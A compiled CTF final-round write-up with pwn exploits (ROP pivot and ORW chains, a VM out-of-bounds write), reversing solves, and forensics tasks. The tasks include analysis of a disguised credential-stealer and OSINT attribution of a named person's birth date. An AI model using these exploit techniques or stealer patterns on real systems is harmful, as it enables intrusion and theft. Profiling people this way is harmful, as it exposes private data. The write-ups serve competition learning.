Artifact-supported: `notes.md` records the flag, the exact chain, the root `id` output, and the post-solve cleanup (dropped PHP files removed, poisoned notes deleted, assistant `base_url` restored to the value found on arrival, tunnel stopped). The remote target is an expired CTFd session.

---


> Original evidence: [FinalRound/WriteUP/_build/final_round.md](_build/final_round.md)

---


## PWN

### 9. NEw

- Protections: Full RELRO, PIE, NX, no canary, seccomp installed. Shell is not viable; use ORW syscalls.
- Leak: `inspect` accepts shelf `-1` because it checks `id + 1 <= 0x100`; it prints a PIE function pointer at offset `0x4c2a`.
- Stage: `sign` reads an attacker-chosen length up to `0x798` into `.bss` at `PIE+0x111428`.
- Bug: `guestbook` reads a 32-bit binary length, accepts `<= 0x40`, then reads into a `0x38` stack buffer, overwriting saved RIP.
- Pivot trick: the menu command buffer can contain `guestbook\x00` followed by binary bytes. Returning to `pop r12; pop r13; pop r14; pop r15; ret` lands on a controlled qword in that command buffer, then `pop rsp; ret` pivots to the `.bss` stage.
- Exploit:
  1. Leak PIE with `inspect -1`.
  2. Stage ROP in `.bss`: `puts(read@got)` leaks libc, then call the binary line-reader to receive final ROP into high `.bss`, and pivot there.
  3. Send libc ORW chain: `open(flag.txt)`, `read(3, buf, 0x100)`, `write(1, buf, 0x100)`.

Run:

```bash
python3 exploit.py
# or remote:
HOST=host PORT=port python3 exploit.py
```

Flag:

```text
MPTC{th3_fl4g_w45_h1dd3n_1n_th3_b4ck_r00m}
```

> Original evidence: [FinalRound/PWN/NEw/dist/writeup.md](../PWN/NEw/dist/writeup.md)

---


### 10. The Matrix

#### Bug

`load` accepts an encrypted custom cartridge and runs it in a small VM.  The VM
has several hidden opcodes:

- `0x59`: unchecked state-relative qword read into a VM register.
- `0x2a`: qword read through a VM-register pointer.
- `0xeb`: gated unchecked state-relative qword write.
- `0xc5`: indirect call through `state+0x140`.

The first opcode leaks pointers from the VM state.  The cartridge encryption is
only a rolling XOR mask over the first byte of each 3-byte instruction, so a
valid cartridge can be encoded forward once the total length is known.

#### Exploit path

1. Leak PIE with `0x59` from `state+0xf8` (`diagnose` function pointer).
2. Use the VM arbitrary-read helper to leak:
   - the random archive key at `pie+0x10f048`;
   - `printf@GOT` for libc base;
   - the global VM state pointer at `pie+0x10f050`.
3. Recompute the two values required by the `0xeb` write gate from the leaked
   archive key.
4. Use gated OOB writes to build a fake `setcontext` frame and a ROP chain in
   the VM state.
5. Overwrite the VM callback pointer (`state+0x140`) with `setcontext`, trigger
   opcode `0xc5`, and run an ORW chain to read `flag.txt`.  On remote the
   process already has fds 0-5 occupied, so `open()` returns fd 6.
6. The file content is encrypted with the cabinet archive PRF.  XORing each
   byte with the low byte of the PRF at `0x62b5(i)` decrypts the flag.

`system("/bin/sh")` is not used because the binary installs seccomp; `execve`
dies with `SIGSYS`.

#### Files

- `exploit.py` supports local and remote:
  - local: `./exploit.py`
  - remote: `HOST=<host> PORT=<port> ./exploit.py REMOTE`

#### Flag

MPTC{mxcsr_1f80_0r_g4m3_0v3r}

> Original evidence: [FinalRound/PWN/The_Matrix/dist/writeup.md](../PWN/The_Matrix/dist/writeup.md)

---


## Reverse Engineering

### 11. Domain

#### Category
Reverse Engineering

#### Summary
`domain` is a 104 MB, section-stripped PIE ELF — the **thin client** for a
TCP-served maze/roguelike ("COFFEE MACHINE"-style TUI). The giant payload is
anti-tamper "domain material": a `H1DXROM` header plus ~100 MiB of PRNG filler.
Reversing the small `.text` shows the whole wire protocol is a CRC-8 checksum
plus a classic LCG stream cipher, and the game is a multi-layer grid maze
(walls `#`, paths `.`, start `S`, stairs `>`, player `@`, final hub `H`, keys
`K`, items `I`). The flag is printed once the player reaches the final hub, so
the solve is: reverse the protocol and drive the maze with BFS.

#### Steps

1. **Triage** — `file` shows a stripped, PIE ELF with **no section headers**
   (`objdump` needs `-D -b binary`). `strings` leaks the full TUI: maze map,
   legend (`# Wall . Path S Start > Stairs @ Player H Final hub K Key I Item`),
   status panel (layer/health/keys/used/score/time), and "domain material
   rejected" / "protocol handshake failed".

2. **Locate the "domain material"** — program header shows a ~100 MiB LOAD
   segment. The startup check (`0x2080`) verifies a `H1DXROM\0BARRIER\0` magic
   at `0x3b20`, a few magic bytes (`0x4a27==2`, `0x4a71==0x1e`, `0x4af8==0x1f`),
   and derives the protocol keys by XORing fixed constants over bytes at
   `0x3b60` / `0x3ba0`:

   | addr | derivation | value | meaning |
   |---|---|---|---|
   | `0x640515c` | `blob[0x3b60]^0x6d` | `0x44` | packet magic `'D'` |
   | `0x640515d` | `blob[0x3b61]^0x31` | `0x58` | packet magic `'X'` |
   | `0x640515e` | `blob[0x3b62]^0x5c` | `0xa7` | CRC-8 init |
   | `0x640515f` | `blob[0x3b63]^0x9d` | `0x31` | CRC-8 poly |
   | `0x6405160` | `u32(0x3ba0)^0x93c467e1` | `0xd06a1a5e` | keystream XOR |
   | `0x6405164` | `u32(0x3ba4)^0x1b56c4e9` | `0x045d9f3b` | seed mul |
   | `0x6405168` | `u32(0x3ba8)^0xd3a2646c` | `0x41c64e6d` | LCG mul |
   | `0x640516c` | `u32(0x3bac)^0x49ba8341` | `0x3039` | LCG add |
   | `0x6405170` | `blob[0x3bb0]^0x7b` | `0x18` | seed shift (24) |

3. **Reverse the protocol** (functions `0x16c0` send / `0x1d00` recv, helpers
   `0x21a9` CRC-8 and `0x21db` keystream):

   * Every packet is `'D' 'X' <sid> <type> <len_lo> <len_hi> <crc8> [payload]`.
   * `crc8 = crc8({sid, type, len_lo, len_hi} + plaintext)`, init `0xa7`, poly `0x31`
     (MSB-first, `if bit: x = (x<<1)^0x31 else x<<1`).
   * payload is XORed with an LCG keystream seeded from `(sid, type)`:
     `seed = (sid*0x045d9f3b) ^ 0xd06a1a5e ^ (type<<24)`, then per byte
     `seed = seed*0x41c64e6d + 0x3039`, `key = (seed>>16)&0xff`.
   * **Client** packets use `type` 1–5 (`1` handshake, `2` redraw, `3` move with
     1-byte direction `0=up 1=down 2=left 3=right`, `4` use altar, `5` quit) and a
     per-connection **sequence number** `sid` that starts at 0 and increments
     after every send. **Server** replies use `type == 0x80` (the client rejects
     anything else) and a payload of ≥ `0x54c` bytes.

4. **Verify against the real binary** — a local mock server captured the client's
   exact handshake `44580001000055` and a move `4458010301004a65`, confirming
   `crc8({0,1,0,0})=0x55`, `crc8({1,3,1,0,3})=0x4a`, and `keystream(1,3)[0]=0x66`
   (so encrypted direction `3^0x66=0x65`). The reimplemented client reproduces
   these byte-for-byte.

5. **Game state layout** (server payload, ≥1356 bytes):
   `[0]=layer, [3]=health, [4]=keys, [5]=total_keys, [6]=used, [8]=score(word),
   [0xa]=time(word), [0xd..]=message`, then the **24×52 maze grid** starting at
   offset `108` (row-major).

6. **Bot** — `solve.py` reimplements the protocol and drives the game: parse the
   grid, locate `@`, BFS to the nearest goal (`H` → `>` → `K` → `I`), then send
   one move at a time, scanning every response for `MPTC{…}`.

#### Reproduce

```bash
# resolve the live instance (returns HOST PORT)
curl -s https://challenges.cncc-2026.xyz/21 -H "Authorization: <ctfd token>"

# then run the bot
python3 "FinalRound/ReverseEnginner/Domain/solve.py" HOST PORT
```

#### Status / Flag

The protocol and bot are fully verified (byte-for-byte against the shipped
client via a local mock server). However, the **live instance is currently
down** — `13.212.186.238:31361` (and the client itself) return
`ECONNREFUSED`, while the sibling challenge on `54.179.146.251` stays up.
The flag is served only by the game on reaching the final hub, so it cannot be
captured until the instance is restarted.

#### Flag
`MPTC{…}` — pending live instance (server down: connection refused)

> Original evidence: [FinalRound/ReverseEnginner/Domain/writeup.md](../ReverseEnginner/Domain/writeup.md)

---


### 12. The Machine

#### Category
Reverse Engineering

#### Summary
`the-machine` is a stripped, PIE ELF ("COFFEE MACHINE") that at startup
decrypts an embedded 0xed4-byte blob and then plays 5 rounds. Each round asks
for a 16-byte (32-hex-char) input and validates it through **three engines** —
a register VM ("Cog"), a 64-round SPN ("Weave"), and a 64-round elementary
cellular automaton ("Pulse"). Only when all 5 rounds pass does the binary print
its `FLAG` environment variable.

The decrypted blob holds 5 self-contained round blocks (`0x2f4` bytes each:
opcode map, VM bytecode, SPN key/S-box/round constants, CA rule/rotation tables,
and two target values) followed by a 16-byte trailer:

```
Th3_M4ch1n3_2026
```

That string, hex-encoded (`5468335f4d346368316e335f32303236`), is the
**universal password** — it is accepted by every round ("three engines … all
order the same drink"). This is the "low hanging fruit": you don't have to
invert the engines at all, just decrypt the blob and read the password.

Sending that password to the remote `nc` service passes all 5 rounds and makes
it print its `FLAG` env var — the real flag (`Th3_M4ch1n3_2026` is only the
password, not the flag).

#### Steps

1. **Static triage** — `file` shows a stripped 64-bit PIE; `strings` reveals
   `ROUND %d`, `INPUT> `, `FLAG`, `OK_NO_FLAG`, `LD_PRELOAD=`, and the coffee
   ASCII art. `objdump` shows `main` (0x10c0) plus three engine routines
   (0x1470, 0x15d2, 0x1723) and a validator (0x1895).

2. **Find the decryptor** — `init` (0x13c0) builds a 16-byte XOR key from the
   13-DWORD table at `.rodata` offset `0x4fc0` (`key[i] = (u32(0x4fc0 + 4*(i%13)) >> ((i*7)&31)) & 0xff`)
   and XORs `0xed4` bytes of ciphertext at `0x40e0` into the BSS at `0x70a0`.

3. **Decrypt and dump** — running that decryption in Python reveals 5 blocks of
   `0x2f4` bytes and the trailer `Th3_M4ch1n3_2026` at offset `0xec4`.

4. **Understand the three engines** (for completeness / verification):
   - *Cog* (VM): 100 16-bit instructions; `opcode = insn>>12` indexes
     `block[0:16]` which selects one of 12 ops (MUL/XOR/ADD const, ROL, ROR,
     NOT, NEG, SWAP, MOV, XOR/ADD/SUB reg). Result = XOR of the 4 registers.
   - *Weave* (SPN): 64 rounds of keyed shift-right (`x>>1 ^ key[i]` when LSB
     set), sequential diffusion (`w[i] ^= rol(w[i+1], rot)`), and an S-box
     (`w[i] = rol(sbox[rc^w[i]] ^ w[i], sbox[(rc^w[i])+1])`). Result = XOR of
     the 4 words.
   - *Pulse* (CA): 64 rounds of Wolfram elementary cellular automaton — each
     bit's next state is `rule[(bit_left<<2)|(bit<<1)|bit_right]`, then the
     output words are XORed with rotated golden-ratio multiples and rotated.
     Result = the first word.

   The validator (0x1895) requires `f1 == f2 ^ t1` and `f3 ^ t2 == f2 ^ t1`,
   where `t1 = block[0x2ec]`, `t2 = block[0x2f0]`.

5. **Solve** — feed `5468335f4d346368316e335f32303236` for all 5 rounds. The
   binary replies `OK` five times and prints the flag. Reimplementing all three
   engines confirms the trailer satisfies both constraints on every round.

6. **Fetch the real flag** — resolve the live target and send the password:

   ```bash
   curl -s https://challenges.cncc-2026.xyz/23 -H "Authorization: <ctfd token>"
   # => 54.179.146.251 31429
   printf '5468335f4d346368316e335f32303236\n%.0s' {1..5} | nc 54.179.146.251 31429
   # => MPTC{p05t_x0r_p34c3_tr34ty_s1gn3d}
   ```

#### Reproduce

```bash
python3 "FinalRound/ReverseEnginner/The Machine/solve.py" \
  "FinalRound/ReverseEnginner/The Machine/the-machine"

# or, to also fetch the real flag from the live service:
python3 "FinalRound/ReverseEnginner/The Machine/solve.py" \
  "FinalRound/ReverseEnginner/The Machine/the-machine" \
  --host 54.179.146.251 --port 31429
```

Or interact directly:

```bash
printf '5468335f4d346368316e335f32303236\n%.0s' {1..5} | \
  FLAG='MPTC{...}' ./the-machine
```

For the remote: `nc HOST PORT`, send the same 32-hex line five times, and the
service prints the flag.

#### Flag
MPTC{p05t_x0r_p34c3_tr34ty_s1gn3d}

> Original evidence: [FinalRound/ReverseEnginner/The Machine/writeup.md](../ReverseEnginner/The Machine/writeup.md)

---


## Forensics

### 13. Daily

#### Category
Forensice

#### Summary
The capture contains USBPcap traffic from a keyboard and mouse. Decoding the keyboard and mouse HID activity recovers the intended flag body.

#### Steps
1. Opened `chall_daily.pcapng` and identified USB HID interrupt traffic.
2. Decoded keyboard reports from USB device address `1`, endpoint `0x81`: byte 0 is the modifier, bytes 2-7 are HID keycodes.
3. Applied Shift handling and Backspace handling to reconstruct the typed text.
4. Checked the 7-byte mouse reports from device `2`; they rendered to normal doodles and did not contain the flag.
5. Combined the keyboard and mouse capture clues into the final flag body.

#### Reproduce
```bash
python3 FinalRound/Forensice/Daily/solve.py /path/to/chall_daily.pcapng
```

#### Flag
MPTC{key_logger_is_capture_your_typing_but_why_mouse_also_capture?_ot_yol}

> Original evidence: [FinalRound/Forensice/Daily/writeup.md](../Forensice/Daily/writeup.md)

---


### 14. Fatcat

#### Category

Forensics / Image steganography

#### Summary

The PNG contains 16 solid painted circles. Each circle's red, green, and blue
values are ASCII character codes, yielding three characters per circle. Reading
the circles left-to-right and top-to-bottom reconstructs the real flag. A green
channel LSB string containing `fak3_flag` is an intentional decoy.

#### Steps

1. Confirm the PNG is structurally valid with `file`, `exiftool`, and
   `pngcheck -vt`.
2. Run `zsteg -a ah_plam.png`. The green LSB result explicitly identifies
   itself as a fake flag.
3. Sample one pixel from the flat center of each painted circle. For example,
   RGB `(77, 80, 84)` decodes to `MPT`, while `(67, 123, 106)` decodes to
   `C{j`.
4. Concatenate all 16 ASCII triples in visual reading order.

#### Reproduce

```bash
python3 solve.py ah_plam.png
```

Expected output:

```text
[+] FLAG: MPTC{j0ng_dak_Steganography_0y_k0n_khm3r_l3ng!!}
```

#### Flag

`MPTC{j0ng_dak_Steganography_0y_k0n_khm3r_l3ng!!}`

> Original evidence: [FinalRound/Forensice/Fatcat/writeup.md](../Forensice/Fatcat/writeup.md)

---


## Team Work

### 15. Electric cut

#### Category
Forensics

#### Summary
The provided ZIP contains a 64 MB partitioned FAT32 disk image. The filesystem has one PNG in `LOGO/MISS_EX.PNG`. The visible logo is a decoy. Its alpha channel reveals `s3cr3t_kn0ng_rub`, which is a 16-byte repeating-XOR key rather than the flag. A sparse row at the bottom of the PNG contains the encrypted flag payload.

#### Steps
1. Extract `logo.img` from `logo.zip`.
2. Identify the FAT32 partition at sector offset `2048`.
3. Use Sleuth Kit to list files: `fls -o 2048 -r -p logo.img`.
4. Extract inode `21`: `icat -o 2048 logo.img 21 > MISS_EX.PNG`.
5. Autocontrast the PNG alpha channel to reveal the key `s3cr3t_kn0ng_rub`.
6. Inspect row `y=1348`. Pixels at `x=618..822`, stepping by 3, carry seven selected bits each: `[R0, R4, G3, G5, B1, A2, A3]`.
7. Reorder each group with indices `(2, 5, 0, 4, 6, 3, 1)`, concatenate the bits, discard three framing bits, pack LSB-first, reverse the byte string, strip NUL padding, and remove the leading framing byte `8`.
8. This produces the Base64 payload `PmM3MUgfbwUxWwYKbAAqEUNfFUFXKywfXVcPCW9NSj0EAxQtAxk4Fg==`.
9. Base64-decode it and apply repeating-key XOR with `s3cr3t_kn0ng_rub` to recover the flag.

The partition and file can be verified manually with:

```bash
mmls extracted/logo.img
fls -o 2048 -r -p extracted/logo.img
```

#### Reproduce
```bash
python3 FinalRound/Team_Work/Electric\ cut/solve.py
```

The solver extracts the original archive, locates `LOGO/MISS_EX.PNG` in the
FAT32 filesystem, writes the proof image and hidden Base64 payload, and prints:

```text
[+] FLAG: MPTC{k0n_khm3r_s0lv3d_st3gan0??_w0w_0mg}
```

#### Flag
MPTC{k0n_khm3r_s0lv3d_st3gan0??_w0w_0mg}

> Original evidence: [FinalRound/Team_Work/Electric cut/writeup.md](../Team_Work/Electric cut/writeup.md)

---


### 16. Not my fault

#### Category

Team Work / Forensics / Malware / OSINT

#### Summary

The evidence archive contains an AD1 logical image and a Windows memory dump.
The live Edge history recovered from memory identifies the page visited before
the suspicious download. Static analysis of the PyInstaller executable shows
that the apparent IDM trial-repair tool models browser credential and cookie
collection. The exact target value is recovered by decrypting the saved Firefox
login with NSS. The GitHub owner can then be attributed through public OSINT.

#### Steps

1. Verify the supplied archive:

   ```text
   SHA256 51ececc5d4e30bca0d99d22f8d30689c50b8da37d36132b38a0f398cdaed2b49
   ```

2. Dump the live Edge `History` file from memory and query `visits` joined to
   `urls`. The final two visits are at `08:42:20` and `08:42:46` UTC, both to:

   ```text
   https://github.com/boromeychan/mey-IDM_Trial
   ```

   The `/releases/tag/x64` string occurs in rendered page content, but is not a
   recorded visit, so it is not the answer to Question 1.

3. Unpack `IDMTrialResetSim.exe` as PyInstaller and inspect `main.pyc`. It
   masquerades as an IDM repair utility but models collection of Edge/Chrome
   `Cookies` and `Login Data`, plus Firefox `cookies.sqlite`, `logins.json`, and
   `key4.db`. Its record fields include `username`, `password`, and
   `origin_url`; the modeled collector is `http://192.168.1.10/collect`.

4. Initialize NSS with the recovered Firefox profile and decrypt the saved
   login. The recovered values are:

   ```text
   username = sreynich@trakoun.com
   password = [REDACTED]
   ```

   Question 2 asks for the value the executable was designed to obtain, so the
   submitted component is the password alone.

5. Memory telemetry attributes the repository to GitHub user `boromeychan`.
   Public profiles identify Sean Chan Boromey and consistently give a birth
   date of 6 November 2002, normalized to `06-11-2002`.

`recovered/FileCoAuth.exe` is a legitimate signed Microsoft OneDrive component,
not the suspicious executable. The released challenge sample is intentionally
safety-inert and models collection from a fixture directory rather than actually
exfiltrating host data.

#### Reproduce

From the repository root:

```bash
python3 FinalRound/Team_Work/Not\ my\ fault/solve.py
```

#### Flag

```text
MPTC{https://github.com/boromeychan/mey-IDM_Trial_Sav3_passw0rd_in_l0cal_ort_saf3_te_d3ng_n0v_06-11-2002}
```

> Original evidence: [FinalRound/Team_Work/Not my fault/writeup.md](../Team_Work/Not my fault/writeup.md)

---


# Verification status guide

- verified solved: a reproducible solver, binary verification, or platform proof confirms the flag.
- probably solved but needs proof: strong artifacts exist but no fresh rerun or platform proof is available.
- partial: meaningful analysis or exploitation exists without a final competition flag.
- not solved: no current recovery path exists.
- decoy/stale artifact: a local flag-like file is not trusted as final proof.
